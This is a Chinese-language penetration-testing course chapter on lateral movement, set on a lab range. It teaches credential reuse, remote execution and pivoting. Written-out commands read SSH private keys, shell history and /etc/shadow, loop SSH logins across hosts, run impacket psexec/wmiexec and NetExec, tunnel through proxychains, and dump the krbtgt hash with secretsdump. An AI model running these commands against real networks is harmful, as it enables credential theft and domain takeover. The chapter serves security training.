横向移动
========================================

本节导学
----------------------------------------

学完本节，你能从一台已拿下的主机出发，按"可达性 → 凭据 → 执行方式 → 留痕"四步走完一次横向，并对每条路线写出前提条件与失败原因。前置知识是 ``auth/ntlm`` 与 ``auth/kerberos`` 的认证流程、``network/tcp`` 的三次握手。真实工作中，横向不是"用哪个工具"的问题，而是"我手上有没有能用的凭据、那条路通不通"的问题。

原理
----------------------------------------

横向移动依赖三样东西同时成立：可复用的凭据、可达的网络路径、目标上可被利用的服务。缺任何一样，动作都停在半路——而三者的排查顺序应该是先网络、再凭据、最后工具，因为绝大多数失败原因是前两个。

可以类比成连锁酒店的内部通行：你有一张万能房卡（凭据），有一部能到所有楼层的员工电梯（网络路径），还要有一个接受房卡的门锁（服务）。三个条件里，"电梯不到那一层"是最常见的，也是最容易被忽略的。

因果链解释了为什么凭据复用如此有效：同一个人往往在多台机器上用同一个本地管理员口令，镜像部署的系统甚至共享同一个本地账号哈希。于是横向的收益不来自"攻破新目标"，而来自"复用旧成果"，这也是防守方要推 LAPS 一类口令随机化的原因。

分类与判断
----------------------------------------

- 凭据复用：同一口令跨主机、同一本地管理员口令、域内通用服务账号。判据是"能否在一台新主机上用旧凭据通过认证"。
- 远程执行：SMB 与计划任务、WMI、WinRM、PsExec 类、SSH、RDP。判据是"目标开放的端口 + 我有的权限"。
- 认证中继：NTLM Relay（SMB/HTTP/LDAP）、强制认证。判据是目标是否关闭 SMB 签名、是否可被触发回连。
- 票据与委派：Pass the Ticket、Kerberoasting、约束与非约束委派、RBCD。判据是能否拿到可用的 TGS 或是否具备写委派属性的权限。
- 身份设施：ADCS 证书、DCSync、组策略与登录脚本。判据是"我是否能以合法接口取得长期凭据"。
- 云与混合身份：同步账号、联合身份、托管身份。判据是本地权限能否兑换成云侧令牌。

简化流程：

::

    立足点 → 本地提权到管理员 → 抓取凭据/票据 → 枚举可达主机与共享
          → 选远程执行方式 → 落地 → 再抓取 → 重复，直到目标达成

前置知识速查
----------------------------------------

- 端口与服务的对应：445 SMB、5985/5986 WinRM、3389 RDP、22 SSH、135 RPC 端点映射。
- 认证失败的区别：``STATUS_LOGON_FAILURE`` 是凭据错，``STATUS_ACCESS_DENIED`` 是权限不够。
- 本地管理员口令复用检测：对一批主机逐个尝试同一组凭据，成功率高说明管理员口令统一。
- 代理下的扫描：``proxychains4`` 只能转发 TCP，所以要用 ``nmap -sT`` 全连接扫描。
- Linux 侧凭据位置：``~/.ssh/id_rsa``、``~/.ssh/known_hosts``、``~/.bash_history``、``/etc/shadow``。

环境准备
----------------------------------------

- 靶场：两台 Linux 目标 ``TARGET`` 与 ``TARGET2``，一台双网卡跳板 ``JUMP_HOST``，一套 GOAD 用于 Windows 侧。
- 变量：准备一份主机清单文件，所有扫描都从清单出发，避免大范围盲扫触发告警。
- 工具：``nmap``、``ssh``、``sshpass``、``proxychains-ng``、``impacket`` 套件、``nxc``\ （NetExec）。

::

    export TARGET=TARGET_IP TARGET2=TARGET2_IP USER=USER PORT=22 JUMP_HOST=JUMP_IP
    printf 'TARGET_IP\nTARGET2_IP\n' > hosts.txt

分步实操
----------------------------------------

第一步：先确认"能不能到"
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    nmap -Pn -sT -p 22,80,443,445,3389,5985 -iL hosts.txt -oG scan.txt
    grep -E "22/open|445/open" scan.txt
    nc -vz TARGET PORT

应看到：``scan.txt`` 里每台主机一行，``Ports:`` 字段列出开放端口。判读：22 开放说明可走 SSH 凭据复用，445 开放且能认证说明可走 SMB 远程执行，全部 ``filtered`` 说明中间有 ACL，需要先解决网络可达性（见 ``tunnel``）而不是换工具。

第二步：清点手上凭据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    ls -la ~/.ssh; cat ~/.ssh/known_hosts 2>/dev/null | head
    grep -RiE "password|passwd|token" ~/.bash_history 2>/dev/null | tail -20
    cat /etc/shadow 2>/dev/null | head -3

应看到：``id_rsa`` 无口令时可直接登录信任该公钥的主机，``known_hosts`` 是一份现成的内网主机清单，历史命令里的口令是明文凭据最直接的来源。判读：凭据要先验证有效性再谈复用——用一条不会留下失败登录的命令验证，例如 ``ssh -o BatchMode=yes``。

第三步：Linux 侧的凭据复用
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    ssh -o BatchMode=yes -i ~/.ssh/id_rsa -p PORT USER@TARGET2 'id; hostname'
    sshpass -p 'PASSWORD' ssh -o StrictHostKeyChecking=no USER@TARGET2 'id'
    for h in $(cat hosts.txt); do timeout 5 ssh -o BatchMode=yes -i ~/.ssh/id_rsa $USER@$h 'id' 2>/dev/null; done

应看到：``uid=...(...)`` 回来即认证成功；批量循环里每台主机一行输出，成功的会带主机名。判读：``Permission denied (publickey)`` 是密钥不被接受，``Connection refused`` 是 sshd 没开或端口不同，``Connection timed out`` 是网络不通——三者对应完全不同的后续动作。

第四步：Windows 侧的远程执行
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    impacket-psexec DOMAIN/USER:PASSWORD@TARGET
    impacket-wmiexec DOMAIN/USER:PASSWORD@TARGET 'whoami /priv'
    nxc smb TARGET -u USER -p PASSWORD -x 'whoami'

应看到：``psexec`` 类工具会创建服务并返回 ``NT AUTHORITY\SYSTEM`` 的 shell；``wmiexec`` 走 135 端口，回显正常但不出落地文件；``nxc`` 输出 ``[+] DOMAIN\USER:PASSWORD (Pwn3d!)`` 表示该凭据在目标上是管理员。判读：``STATUS_LOGON_FAILURE`` 是凭据问题，``STATUS_ACCESS_DENIED`` 是凭据有效但权限不足，此时改用读取类操作（``secretsdump`` 读注册表）而不是执行类。

第五步：借代理进入不可直连网段
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    ssh -D 1080 -N -f USER@JUMP_HOST
    tail -3 /etc/proxychains4.conf
    proxychains4 -f /etc/proxychains4.conf nmap -sT -Pn -p 22,445,3389 TARGET2
    proxychains4 -f /etc/proxychains4.conf ssh USER@TARGET2 'id'

应看到：``proxychains4.conf`` 末尾一行是 ``socks5 127.0.0.1 1080``；``nmap -sT`` 能扫出端口说明代理链路可用。判读：``-sS`` 半连接扫描在代理下不工作，因为代理只转发完整的 TCP 连接；DNS 解析失败时把配置改成 ``proxy_dns`` 或直接用 IP。

第六步：在新主机上继续取凭据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    impacket-secretsdump DOMAIN/USER:PASSWORD@TARGET -just-dc-user krbtgt
    ssh USER@TARGET2 'sudo -n -l; ls -la ~/.ssh; cat ~/.bash_history | tail -20'

应看到：``secretsdump`` 输出 ``krbtgt:502:aad3b...:...:::`` 形式的哈希，这是黄金票据的材料；Linux 侧则常拿到新的私钥与新的可 sudo 命令。判读：拿到哈希不等于拿到权限，还要判断目标是否开启了凭据保护（Credential Guard、LSA 保护），哈希能不能用要靠实际认证验证。

验证与判读
----------------------------------------

- 成功判据：在目标主机上执行 ``id`` 或 ``whoami`` 并拿到预期身份，且能重复一次（排除偶然成功）。
- 失败先查三件事：端口是否真的可达（``nc -vz``）、凭据是否有效（换一台已知可登录的主机验证）、目标是否限制了来源（主机防火墙、登录时段、允许的认证方式）。
- 判读方法：每跳都记录"来源主机、目标主机、凭据、执行方式、结果、时间"，横向链条一长，没有记录就一定会乱。

常见坑
----------------------------------------

- 拿哈希直接去登录失败：现象是认证被拒，原因是目标只允许 NTLMv2 或已启用凭据保护，需要走 Pass the Ticket 或改用明文口令。
- ``psexec`` 一跑就蓝屏或被杀：现象是服务创建被拦截，原因是 EDR 监控服务安装，改用 ``wmiexec`` 这类无落地文件的方式。
- 代理下扫描全是 ``filtered``：现象是没有任何结果，原因是用了 ``-sS`` 或 ICMP 探测，代理不支持，改 ``-sT -Pn``。
- 批量登录把账号锁死：现象是后续全部认证失败，原因是触发了账户锁定策略，横向必须先看口令策略。
- 大范围扫描触发告警：现象是几分钟后目标下线，原因是并发与速率过高，需按目标规模控制。

练习
----------------------------------------

1. 用 ``hosts.txt`` 加 ``nmap -iL`` 完成一次网段可达性盘点，输出成三列：主机、开放端口、可用的认证方式。
2. 在靶场里用同一组凭据测试十台主机的 SSH，统计复用率，并说明这对防守方意味着什么。
3. 分别用 ``psexec`` 与 ``wmiexec`` 登录同一台 Windows，对比两者在目标上留下的日志与文件差异。
4. 通过 ``ssh -D`` 加 ``proxychains4`` 完成一次跨网段扫描，解释为什么必须用 ``-sT``。
5. 综合题：只给你一份 ``scan.txt`` 与一组凭据，规划一条从入口到域控的最短路径，并标注每一跳的判据与留痕点。

小结
----------------------------------------

原理是"凭据 + 路径 + 服务"三者同时成立；判据是"端口可达、认证通过、权限足够"三层依次验证；动作是先网络后凭据、小步验证、逐跳记录。复用优于攻破，控制速率优于扩大范围。

参考链接
----------------------------------------

- `MITRE ATT&CK Lateral Movement <https://attack.mitre.org/tactics/TA0008/>`_
- `MITRE ATT&CK Remote Services <https://attack.mitre.org/techniques/T1021/>`_
- `Impacket <https://github.com/fortra/impacket>`_
- `NetExec <https://github.com/Pennyw0rth/NetExec>`_